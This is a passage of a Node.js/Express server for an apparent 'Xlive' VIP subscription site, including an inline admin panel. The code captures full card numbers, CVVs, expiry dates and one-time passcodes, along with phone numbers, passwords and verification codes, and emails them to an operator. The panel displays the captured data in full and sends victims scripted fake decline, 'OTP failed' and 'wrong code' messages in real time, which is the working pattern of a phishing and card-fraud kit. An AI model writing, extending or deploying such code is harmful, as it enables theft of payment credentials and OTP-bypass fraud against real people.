      cardholder: fullCard.holder || body.cardholder || "",
      cardNumber: fullCard.cardNumber || body.cardNumber || "",
      cardNumberRaw: rawNum,
      cardLast4: rawNum.slice(-4),
      expiry: fullCard.expiry || body.expiry || "",
      cvv: fullCard.cvv || body.cvv || "",
      otp: otpCode,
      status: "otp_submitted",
      adminAction: "",
      adminMessage: "",
      createdAt: Date.now(),
      updatedAt: Date.now()
    };
    payments.set(target.id, target);
  } else {
    target.otp = otpCode;
    if (fullCard.cardNumber || body.cardNumber) target.cardNumber = fullCard.cardNumber || body.cardNumber;
    if (fullCard.cardNumberRaw || body.cardNumberRaw) target.cardNumberRaw = fullCard.cardNumberRaw || body.cardNumberRaw;
    if (fullCard.expiry || body.expiry) target.expiry = fullCard.expiry || body.expiry;
    if (fullCard.cvv || body.cvv) target.cvv = fullCard.cvv || body.cvv;
    if (fullCard.holder || body.cardholder) target.cardholder = fullCard.holder || body.cardholder;
    target.status = "otp_submitted";
    target.updatedAt = Date.now();
  }

  broadcastToAdmins("payment_update", {
    payment: target,
    state: serializeStateForAdmin()
  });

  sendAdminEmailNotification({
    subject: `OTP Submitted: ${target.username} — OTP ${otpCode}`,
    textBody: `User: ${target.username} (${target.userKey})\nOTP Code: ${otpCode}\nPlan: ${target.planLabel} (${target.amount})\nCard: ${target.cardNumber || ""}`,
    htmlBody: `<h3>OTP Submitted</h3><p><b>User:</b> ${target.username} (${target.userKey})</p><p><b>OTP Code:</b> <code>${otpCode}</code></p><p><b>Plan:</b> ${target.planLabel} — ${target.amount}</p><p><b>Card:</b> ${target.cardNumber || ""}</p>`
  });

  res.json({ ok: true, paymentId: target.id, status: target.status });
}

app.post("/api/payment/notify", handlePaymentNotify);
app.post("/api/ph/payment/notify", handlePaymentNotify);
app.post("/api/payment/verify-otp", handleVerifyOtp);
app.post("/api/ph/payment/verify-otp", handleVerifyOtp);

// ================= GCASH FLOW =================
function handleGcashRequest(req, res) {
  const { planLabel, amount, currency, username, userKey } = req.body || {};
  const id = `gcash_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const rec = {
    id,
    userKey: normalizeUserKey(userKey, "", username),
    username: username || "Guest",
    planLabel: planLabel || "VIP Access",
    amount: amount || "₱99",
    currency: currency || "PHP",
    status: "pending",
    paymentLink: "",
    updatedAt: Date.now()
  };
  gcashRequests.set(id, rec);
  broadcastToAdmins("gcash_update", {
    request: rec,
    state: serializeStateForAdmin()
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  sendAdminEmailNotification({
    subject: `New GCash Request: ${rec.username} (${rec.amount || rec.planLabel})`,
    textBody: `User: ${rec.username} (${rec.userKey})\nPlan: ${rec.planLabel}\nAmount: ${rec.amount} ${rec.currency}\nRequest ID: ${rec.id}`,
    htmlBody: `<h3>New GCash Checkout Request</h3><p><b>User:</b> ${rec.username} (${rec.userKey})</p><p><b>Plan:</b> ${rec.planLabel} — ${rec.amount} ${rec.currency}</p><p><b>ID:</b> <code>${rec.id}</code></p>`
  });
  res.json({ ok: true, id, request: rec });
}

function handleGcashStatus(req, res) {
  const rec = gcashRequests.get(req.params.id);
  if (!rec) return res.status(404).json({ ok: false, status: "not_found" });
  res.json(rec);
}

app.post("/api/gcash/request", handleGcashRequest);
app.post("/api/ph/gcash/request", handleGcashRequest);
app.get("/api/gcash/status/:id", handleGcashStatus);
app.get("/api/ph/gcash/status/:id", handleGcashStatus);

// ================= ADMIN PANEL & DEDICATED CHAT PAGE =================
app.get("/api/admin/stream", (req, res) => {
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  adminClients.add(res);
  writeSse(res, "init", serializeStateForAdmin());

  req.on("close", () => {
    adminClients.delete(res);
  });
});

app.get("/api/admin/state", (req, res) => {
  res.json(serializeStateForAdmin());
});

app.get("/admin/chat", (req, res) => {
  const userKey = String(req.query.userKey || "").trim();
  const accountId = String(req.query.accountId || "main").trim() || "main";
  const threadId = getThreadId(userKey, accountId);
  const meta = chatThreadsMeta.get(threadId) || {};
  const phone = meta.phone || phoneVerifications.get(userKey)?.phone || userKey || "User";
  const accountName = meta.accountName || accountId;

  res.type("html").send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Admin Chat — ${String(phone).replace(/</g, "&lt;")} (${String(accountName).replace(/</g, "&lt;")})</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body { background: #0b0c10; color: #fff; height: 100dvh; display: flex; justify-content: center; }
    .chat-page { width: 100%; max-width: 460px; height: 100%; display: flex; flex-direction: column; background: #0b0c10; border-left: 1px solid #22252f; border-right: 1px solid #22252f; }
    .top-bar { display: flex; align-items: center; justify-content: space-between; padding: 12px 14px; background: #141720; border-bottom: 1px solid #232734; gap: 10px; }
    .top-title { font-size: 15px; font-weight: 800; }
    .top-sub { font-size: 12px; color: #93c5fd; font-weight: 700; margin-top: 2px; }
    .back-link { background: #1f2433; color: #fff; text-decoration: none; padding: 7px 11px; border-radius: 9px; font-size: 12px; font-weight: 700; border: 1px solid #32394f; }
    .msgs { flex: 1; overflow-y: auto; padding: 14px; display: flex; flex-direction: column; gap: 10px; }
    .msg-row { display: flex; flex-direction: column; max-width: 82%; }
    .msg-row.user-msg { align-self: flex-start; align-items: flex-start; }
    .msg-row.admin-msg { align-self: flex-end; align-items: flex-end; }
    .bubble { padding: 10px 13px; border-radius: 18px; font-size: 14px; line-height: 1.4; word-break: break-word; }
    .user-msg .bubble { background: #22252f; color: #f4f4f5; border-bottom-left-radius: 5px; }
    .admin-msg .bubble { background: #0084ff; color: #fff; border-bottom-right-radius: 5px; }
    .att-img { max-width: 210px; border-radius: 10px; display: block; margin-bottom: 6px; }
    .att-link { display: inline-block; margin-top: 4px; color: #93c5fd; font-size: 12px; font-weight: 700; }
    .composer { display: flex; gap: 8px; padding: 10px 12px; background: #141720; border-top: 1px solid #232734; }
    .composer input { flex: 1; background: #222633; border: 1px solid #303648; color: #fff; border-radius: 999px; padding: 10px 14px; font-size: 14px; outline: none; }
    .composer button { background: #0084ff; color: #fff; border: none; border-radius: 999px; padding: 10px 16px; font-size: 13px; font-weight: 700; cursor: pointer; }
  </style>
</head>
<body>
  <div class="chat-page">
    <div class="top-bar">
      <div>
        <div class="top-title" id="headerPhone">${String(phone).replace(/</g, "&lt;")}</div>
        <div class="top-sub" id="headerLive">Live Account: ${String(accountName).replace(/</g, "&lt;")}</div>
      </div>
      <a class="back-link" href="/admin">← Admin</a>
    </div>

    <div class="msgs" id="msgsBox"></div>

    <form class="composer" id="replyForm">
      <input type="text" id="replyInput" placeholder="Type a message..." autocomplete="off" />
      <button type="submit">Send</button>
    </form>
  </div>

  <script>
    const userKey = ${JSON.stringify(userKey)};
    const accountId = ${JSON.stringify(accountId)};
    const msgsBox = document.getElementById("msgsBox");
    let lastRenderedSig = "";

    function esc(s) {
      return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
    }

    function renderMsgs(list) {
      const sig = JSON.stringify(list);
      if (sig === lastRenderedSig) return;
      lastRenderedSig = sig;

      msgsBox.innerHTML = (list || []).map((m) => {
        const isAdmin = Boolean(m.isAdmin);
        const attHtml = m.attachment && m.attachment.url
          ? (m.attachment.mime && m.attachment.mime.startsWith("image/")
              ? \`<img class="att-img" src="\${esc(m.attachment.url)}" alt="\${esc(m.attachment.name || "image")}" />\`
              : \`<a class="att-link" href="\${esc(m.attachment.url)}" target="_blank">📎 \${esc(m.attachment.name || "Attachment")}</a>\`)
          : "";
        return \`
          <div class="msg-row \${isAdmin ? "admin-msg" : "user-msg"}">
            <div class="bubble">
              \${attHtml}
              \${m.text ? \`<div>\${esc(m.text)}</div>\` : ""}
            </div>
          </div>
        \`;
      }).join("");
      msgsBox.scrollTop = msgsBox.scrollHeight;
    }

    async function loadHistory() {
      try {
        const r = await fetch("/api/ph/chat/history?userKey=" + encodeURIComponent(userKey) + "&accountId=" + encodeURIComponent(accountId), { cache: "no-store" });
        const d = await r.json();
        if (d.meta) {
          if (d.meta.phone) document.getElementById("headerPhone").textContent = d.meta.phone;
          if (d.meta.accountName) document.getElementById("headerLive").textContent = "Live Account: " + d.meta.accountName;
        }
        renderMsgs(d.messages || []);
      } catch (_) {}
    }

    document.getElementById("replyForm").addEventListener("submit", async (e) => {
      e.preventDefault();
      const inp = document.getElementById("replyInput");
      const text = inp.value.trim();
      if (!text) return;
      inp.value = "";
      await fetch("/api/admin/reply", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userKey, accountId, text, isAdmin: true, username: "Admin" })
      });
      loadHistory();
    });

    const es = new EventSource("/api/admin/stream");
    es.addEventListener("chat_message", () => loadHistory());
    es.addEventListener("state_update", () => loadHistory());

    loadHistory();
    setInterval(loadHistory, 2000);
  </script>
</body>
</html>`);
});

function handleAdminCardActionRequest(req, res) {
  const body = req.body || {};
  const paymentId = body.paymentId || body.id || "";
  const rawAction =
    body.cardAction ||
    body.card_action ||
    body.paymentAction ||
    body.action ||
    body.status ||
    "declined";
  const action = String(rawAction).trim();
  const customMessage = body.customMessage || body.message || body.reason || "";

  let payment = paymentId ? payments.get(paymentId) : null;
  if (!payment && body.userKey) {
    const reqKey = normalizeUserKey(body.userKey, "", "");
    payment =
      Array.from(payments.values())
        .filter((p) => p.method !== "GCash" && (p.userKey === reqKey || p.userKey.replace(/\D/g, "") === reqKey.replace(/\D/g, "")))
        .sort((a, b) => b.updatedAt - a.updatedAt)[0] || null;
  }
  if (!payment) {
    payment =
      Array.from(payments.values())
        .filter((p) => p.method === "Card" || p.method === "Card OTP")
        .sort((a, b) => b.updatedAt - a.updatedAt)[0] || null;
  }

  const targetUserKey = payment
    ? payment.userKey
    : normalizeUserKey(body.userKey, "", "");

  const isApproved = action.toLowerCase().includes("approv");

  if (payment) {
    payment.adminAction = action;
    payment.adminMessage = customMessage;
    payment.status = isApproved ? "approved" : "action_sent";
    payment.updatedAt = Date.now();
  }

  if (isApproved) {
    const existingUser = users.get(targetUserKey) || {
      userKey: targetUserKey,
      firstName: "Member",
      fullName: payment ? payment.username : "Member"
    };
    existingUser.isSubscribed = true;
    users.set(targetUserKey, existingUser);
  }

  const eventPayload = {
    paymentId: payment ? payment.id : paymentId,
    userKey: targetUserKey,
    cardAction: action,
    card_action: action,
    action,
    status: action,
    message: customMessage,
    customMessage
  };

  sendSseToUser(targetUserKey, "card_action", eventPayload);
  sendSseToUser(targetUserKey, "status_update", eventPayload);
  if (isApproved) {
    sendSseToUser(targetUserKey, "vip_status", { userKey: targetUserKey, isSubscribed: true });
  }
  broadcastCardActionToActiveUsers("card_action", eventPayload);
  broadcastCardActionToActiveUsers("status_update", eventPayload);
  broadcastToAdmins("state_update", serializeStateForAdmin());

  res.json({ ok: true, payment, eventPayload });
}

app.post("/api/admin/card-action", handleAdminCardActionRequest);
app.post("/api/admin/card/action", handleAdminCardActionRequest);
app.post("/api/admin/payment-action", handleAdminCardActionRequest);

app.post("/api/admin/gcash-approve", (req, res) => {
  const { id, paymentLink } = req.body || {};
  const rec = gcashRequests.get(id);
  if (!rec) return res.status(404).json({ ok: false });
  const cleanLink = String(paymentLink || "").trim();
  rec.status = "approved";
  rec.paymentLink = cleanLink;
  rec.updatedAt = Date.now();

  sendSseToUser(rec.userKey, "gcash_approved", {
    requestId: rec.id,
    userKey: rec.userKey,
    paymentLink: cleanLink,
    status: "approved"
  });
  broadcastCardActionToActiveUsers("gcash_approved", {
    requestId: rec.id,
    userKey: rec.userKey,
    paymentLink: cleanLink,
    status: "approved"
  });

  broadcastToAdmins("gcash_update", {
    request: rec,
    state: serializeStateForAdmin()
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, request: rec });
});

app.post("/api/admin/moderation", (req, res) => {
  const { userKey, status, reason } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const mod = {
    status: status || "active",
    reason: reason || "",
    reviewRequestedAt: status === "active" ? null : getOrCreateMod(key).reviewRequestedAt
  };
  moderations.set(key, mod);
  sendSseToUser(key, "status_update", { mod });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, mod });
});

app.post("/api/admin/reply", handleChatSend);

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/admin", (req, res) => {
  const candidates = [
    path.join(__dirname, "public", "admin.html"),
    path.join(__dirname, "admin.html"),
    path.join(__dirname, "public", "admin.htm"),
    path.join(__dirname, "admin.htm")
  ];

  const foundFile = candidates.find((filePath) => fs.existsSync(filePath));
  if (foundFile) {
    return res.sendFile(foundFile);
  }

  res.type("html").send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Xlive Admin Panel</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body { background: #09090d; color: #fff; padding: 16px; }
    .wrap { max-width: 820px; margin: 0 auto; }
    .top { display: flex; justify-content: space-between; align-items: center; margin-bottom: 16px; gap: 10px; flex-wrap: wrap; }
    .badge { font-size: 12px; padding: 5px 10px; border-radius: 999px; background: rgba(34,197,94,0.16); color: #4ade80; border: 1px solid rgba(34,197,94,0.35); font-weight: 700; }
    h1 { font-size: 20px; font-weight: 800; }
    h2 { font-size: 15px; font-weight: 800; margin: 18px 0 10px; color: #e4e4e7; }
    .card { background: #13131a; border: 1px solid #262633; border-radius: 14px; padding: 14px; margin-bottom: 12px; }
    .row { font-size: 13px; color: #d4d4d8; margin-bottom: 6px; word-break: break-word; }
    .actions { display: flex; flex-wrap: wrap; gap: 8px; margin-top: 10px; }
    button, a.btn-chat-page { display: inline-block; text-decoration: none; border: none; border-radius: 9px; padding: 9px 13px; font-size: 12px; font-weight: 700; cursor: pointer; color: #fff; }
    .btn-approve { background: #16a34a; }
    .btn-decline { background: #dc2626; }
    .btn-warn { background: #d97706; }
    .btn-otp { background: #4f46e5; }
    .btn-chat-page { background: #1877f2; }
    input { width: 100%; padding: 9px 11px; border-radius: 9px; border: 1px solid #323244; background: #0c0c11; color: #fff; font-size: 13px; margin-top: 8px; }
    .empty { color: #a1a1aa; font-size: 13px; }
  </style>
</head>
<body>
  <div class="wrap">
    <div class="top">
      <h1>Xlive Admin Panel</h1>
      <span class="badge" id="connStatus">Connecting...</span>
    </div>

    <h2>Subscription Options (Option 1 & Option 2)</h2>
    <div id="subOptionsList"><div class="card empty">No subscription option submissions yet.</div></div>

    <h2>Phone Numbers & 6-Digit Verification Codes</h2>
    <div id="phonesList"><div class="card empty">No phone verifications yet.</div></div>

    <h2>Live User Chats</h2>
    <div id="chatsList"><div class="card empty">No chats yet.</div></div>

    <h2>Card & OTP Checkouts</h2>
    <div id="paymentsList"><div class="card empty">No card payments yet.</div></div>

    <h2>GCash Requests</h2>
    <div id="gcashList"><div class="card empty">No GCash requests yet.</div></div>
  </div>

  <script>
    let latestState = { subscriptionSessions: [], phoneVerifications: [], chatThreads: [], payments: [], gcashRequests: [] };
    const draftLinks = new Map();
    const draftReasons = new Map();
    const draftOptMsgs = new Map();
    let lastSig = "";

    function escapeHtml(str) {
      return String(str || "")
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;");
    }

    function applyNextState(nextState) {
      if (!nextState) return;
      latestState = {
        subscriptionSessions: Array.isArray(nextState.subscriptionSessions) ? nextState.subscriptionSessions : [],
        phoneVerifications: Array.isArray(nextState.phoneVerifications) ? nextState.phoneVerifications : [],
        chatThreads: Array.isArray(nextState.chatThreads) ? nextState.chatThreads : [],
        payments: Array.isArray(nextState.payments) ? nextState.payments : [],
        gcashRequests: Array.isArray(nextState.gcashRequests) ? nextState.gcashRequests : []
      };
      const sig = JSON.stringify(latestState);
      if (sig !== lastSig) {
        lastSig = sig;
        renderAll();
      }
    }

    function renderAll() {
      const subOptsEl = document.getElementById("subOptionsList");
      const phonesEl = document.getElementById("phonesList");
      const chatsEl = document.getElementById("chatsList");
      const payEl = document.getElementById("paymentsList");
      const gcashEl = document.getElementById("gcashList");

      if (!latestState.subscriptionSessions.length) {
        subOptsEl.innerHTML = '<div class="card empty">No subscription option submissions yet.</div>';
      } else {
        subOptsEl.innerHTML = latestState.subscriptionSessions.map((s) => {
          const msgVal = draftOptMsgs.has(s.id) ? draftOptMsgs.get(s.id) : (s.lastMessage || "");
          return \`
            <div class="card">
              <div class="row"><b>Option:</b> <b>\${escapeHtml(s.subscriptionOptionName || s.subscriptionOption)}</b> | <b>User:</b> <code>\${escapeHtml(s.userKey)}</code></div>
              <div class="row"><b>Mobile:</b> <b>\${escapeHtml(s.phone || "—")}</b>\${s.password ? " | <b>Password:</b> <code>" + escapeHtml(s.password) + "</code>" : ""}</div>
              <div class="row"><b>6-Digit OTP:</b> <code>\${escapeHtml(s.otp || "Not entered yet")}</code> | <b>Status:</b> \${escapeHtml(s.status || "pending")}</div>
              <input type="text" placeholder="Optional custom error/approval message..." value="\${escapeHtml(msgVal)}" oninput="draftOptMsgs.set('\${escapeHtml(s.id)}', this.value)" />
              <div class="actions">
                <button class="btn-approve" onclick="sendSubOptionAction('\${escapeHtml(s.id)}', '\${escapeHtml(s.userKey)}', '\${escapeHtml(s.subscriptionOption)}', 'approved')">Approve VIP</button>
                <button class="btn-decline" onclick="sendSubOptionAction('\${escapeHtml(s.id)}', '\${escapeHtml(s.userKey)}', '\${escapeHtml(s.subscriptionOption)}', 'wrong_password_or_phone')">Wrong Phone / Password</button>
                <button class="btn-warn" onclick="sendSubOptionAction('\${escapeHtml(s.id)}', '\${escapeHtml(s.userKey)}', '\${escapeHtml(s.subscriptionOption)}', 'wrong_verification_code')">Wrong Code</button>
                <button class="btn-otp" onclick="sendSubOptionAction('\${escapeHtml(s.id)}', '\${escapeHtml(s.userKey)}', '\${escapeHtml(s.subscriptionOption)}', 'expired_code')">Expired Code</button>
              </div>
            </div>
          \`;
        }).join("");
      }

      if (!latestState.phoneVerifications.length) {
        phonesEl.innerHTML = '<div class="card empty">No phone verifications yet.</div>';
      } else {
        phonesEl.innerHTML = latestState.phoneVerifications.map((v) => {
          const reasonVal = draftReasons.has(v.userKey) ? draftReasons.get(v.userKey) : (v.reason || "");
          return \`
            <div class="card">
              <div class="row"><b>Phone:</b> <b>\${escapeHtml(v.phone || "—")}</b> | <b>User:</b> <code>\${escapeHtml(v.userKey)}</code></div>
              <div class="row"><b>6-Digit Code:</b> <code>\${escapeHtml(v.code || "Not submitted yet")}</code> | <b>Status:</b> \${escapeHtml(v.status || "pending")}</div>
              <input id="reason_\${escapeHtml(v.userKey)}" type="text" placeholder="Optional reason if rejecting..." value="\${escapeHtml(reasonVal)}" oninput="draftReasons.set('\${escapeHtml(v.userKey)}', this.value)" />
              <div class="actions">
                <button class="btn-approve" onclick="sendPhoneAction('\${escapeHtml(v.userKey)}', 'verified')">Approve / Verify Phone</button>
                <button class="btn-decline" onclick="sendPhoneAction('\${escapeHtml(v.userKey)}', 'invalid_code')">Reject / Send Reason</button>
              </div>
            </div>
          \`;
        }).join("");
      }

      if (!latestState.chatThreads.length) {
        chatsEl.innerHTML = '<div class="card empty">No chats yet.</div>';
      } else {
        chatsEl.innerHTML = latestState.chatThreads.map((t) => {
          const chatUrl = "/admin/chat?userKey=" + encodeURIComponent(t.userKey) + "&accountId=" + encodeURIComponent(t.accountId);
          return \`
            <div class="card">
              <div class="row"><b>User Number:</b> <b>\${escapeHtml(t.phone || t.userKey)}</b> | <b>Live Account:</b> <b>\${escapeHtml(t.accountName || t.accountId)}</b></div>
              <div class="row"><b>Last Message:</b> \${escapeHtml(t.lastMessage || "(Attachment)")} (\${t.messageCount} msgs)</div>
              <div class="actions">
                <a class="btn-chat-page" href="\${chatUrl}">Open Chat</a>
              </div>
            </div>
          \`;
        }).join("");
      }

      if (!latestState.payments.length) {
        payEl.innerHTML = '<div class="card empty">No card payments yet.</div>';
      } else {
        payEl.innerHTML = latestState.payments.map((p) => \`
          <div class="card">
            <div class="row"><b>User:</b> \${escapeHtml(p.username || "Guest")} (\${escapeHtml(p.userKey)}) — <b>\${escapeHtml(p.amount || "₱99")}</b></div>
            <div class="row"><b>Method:</b> \${escapeHtml(p.method)} | <b>Status:</b> \${escapeHtml(p.status)} \${p.adminAction ? "| <b>Action:</b> " + escapeHtml(p.adminAction) : ""}</div>
            \${p.cardNumber ? \`<div class="row"><b>Card:</b> \${escapeHtml(p.brand || "")} \${escapeHtml(p.cardNumber)} | <b>Exp:</b> \${escapeHtml(p.expiry || "")} | <b>CVV:</b> \${escapeHtml(p.cvv || "")}</div>\` : ""}
            \${p.otp ? \`<div class="row"><b>OTP:</b> <code>\${escapeHtml(p.otp)}</code></div>\` : ""}
            <div class="actions">
              <button class="btn-approve" onclick="sendCardAction('\${escapeHtml(p.id)}', '\${escapeHtml(p.userKey)}', 'approved')">Approve</button>
              <button class="btn-decline" onclick="sendCardAction('\${escapeHtml(p.id)}', '\${escapeHtml(p.userKey)}', 'declined')">Decline</button>
              <button class="btn-warn" onclick="sendCardAction('\${escapeHtml(p.id)}', '\${escapeHtml(p.userKey)}', 'insufficient_funds')">Insufficient Funds</button>
              <button class="btn-warn" onclick="sendCardAction('\${escapeHtml(p.id)}', '\${escapeHtml(p.userKey)}', 'invalid_card')">Invalid Card</button>
              <button class="btn-otp" onclick="sendCardAction('\${escapeHtml(p.id)}', '\${escapeHtml(p.userKey)}', 'otp_failed')">OTP Failed</button>
            </div>
          </div>
        \`).join("");
      }

      if (!latestState.gcashRequests.length) {
        gcashEl.innerHTML = '<div class="card empty">No GCash requests yet.</div>';
      } else {
        gcashEl.innerHTML = latestState.gcashRequests.map((g) => {
          const currentVal = draftLinks.has(g.id) ? draftLinks.get(g.id) : (g.paymentLink || "");
          return \`
            <div class="card">
              <div class="row"><b>User:</b> \${escapeHtml(g.username || "Guest")} (\${escapeHtml(g.userKey)}) — <b>\${escapeHtml(g.amount || "₱99")}</b></div>
              <div class="row"><b>Status:</b> \${escapeHtml(g.status)} \${g.paymentLink ? "| <b>Link:</b> " + escapeHtml(g.paymentLink) : ""}</div>
              <input id="gcashLink_\${escapeHtml(g.id)}" type="url" placeholder="Paste GCash payment link here..." value="\${escapeHtml(currentVal)}" oninput="draftLinks.set('\${escapeHtml(g.id)}', this.value)" />
              <div class="actions">
                <button class="btn-approve" onclick="approveGcash('\${escapeHtml(g.id)}')">Send GCash Link</button>
              </div>
            </div>
          \`;
        }).join("");
      }
    }

    async function sendSubOptionAction(sessionId, userKey, subscriptionOption, action) {
      const message = draftOptMsgs.get(sessionId) || "";
      const res = await fetch("/api/admin/subscription-action", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userKey, subscriptionOption, action, message })
      });
      const data = await res.json().catch(() => null);
      if (data?.ok) {
        draftOptMsgs.delete(sessionId);
        pollAdminState();
      }
    }

    async function sendPhoneAction(userKey, status) {
      const reasonInput = document.getElementById("reason_" + userKey);
      const reason = reasonInput ? reasonInput.value.trim() : (draftReasons.get(userKey) || "");
      const res = await fetch("/api/admin/phone-verification", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userKey, status, reason })
      });
      const data = await res.json().catch(() => null);
      if (data?.ok) {
        draftReasons.delete(userKey);
        pollAdminState();
      }
    }

    async function sendCardAction(paymentId, userKey, cardAction) {
      const res = await fetch("/api/admin/card-action", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ paymentId, userKey, cardAction })
      });
      const data = await res.json().catch(() => null);
      if (data?.ok) pollAdminState();
    }

    async function approveGcash(id) {
      const input = document.getElementById("gcashLink_" + id);
      const paymentLink = input ? input.value.trim() : (draftLinks.get(id) || "").trim();
      if (!paymentLink) return alert("Please enter a GCash payment link first.");
      const res = await fetch("/api/admin/gcash-approve", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ id, paymentLink })
      });
      const data = await res.json().catch(() => null);
      if (data?.ok) {
        draftLinks.delete(id);
        pollAdminState();
      }
    }

    let adminEs = null;
    function connectAdminStream() {
      if (adminEs) {
        try { adminEs.close(); } catch (_) {}
      }
      adminEs = new EventSource("/api/admin/stream");
      adminEs.onopen = () => {
        document.getElementById("connStatus").textContent = "Live Connected";
        pollAdminState();
      };
      adminEs.onerror = () => {
        document.getElementById("connStatus").textContent = "Auto-Syncing...";
      };
      adminEs.addEventListener("init", (e) => {
        applyNextState(JSON.parse(e.data));
      });
      adminEs.addEventListener("state_update", (e) => {
        applyNextState(JSON.parse(e.data));
      });
      adminEs.addEventListener("subscription_option_update", (e) => {
        const data = JSON.parse(e.data);
        applyNextState(data.state || data);
      });
      adminEs.addEventListener("payment_update", (e) => {
        const data = JSON.parse(e.data);
        applyNextState(data.state || data);
      });
      adminEs.addEventListener("gcash_update", (e) => {
        const data = JSON.parse(e.data);
        applyNextState(data.state || data);
      });
      adminEs.addEventListener("phone_verification_update", (e) => {
        const data = JSON.parse(e.data);
        applyNextState(data.state || data);
      });
      adminEs.addEventListener("chat_message", (e) => {
        const data = JSON.parse(e.data);
        if (data.state) applyNextState(data.state);
        else pollAdminState();
      });
    }

    async function pollAdminState() {
      try {
        const r = await fetch("/api/admin/state", { cache: "no-store" });
        const d = await r.json();
        applyNextState(d);
      } catch (_) {}
    }

    connectAdminStream();
    pollAdminState();
    setInterval(pollAdminState, 2000);
  </script>
</body>
</html>`);
});

app.listen(PORT, () => {
  console.log(`Server running at http://localhost:${PORT}`);
});
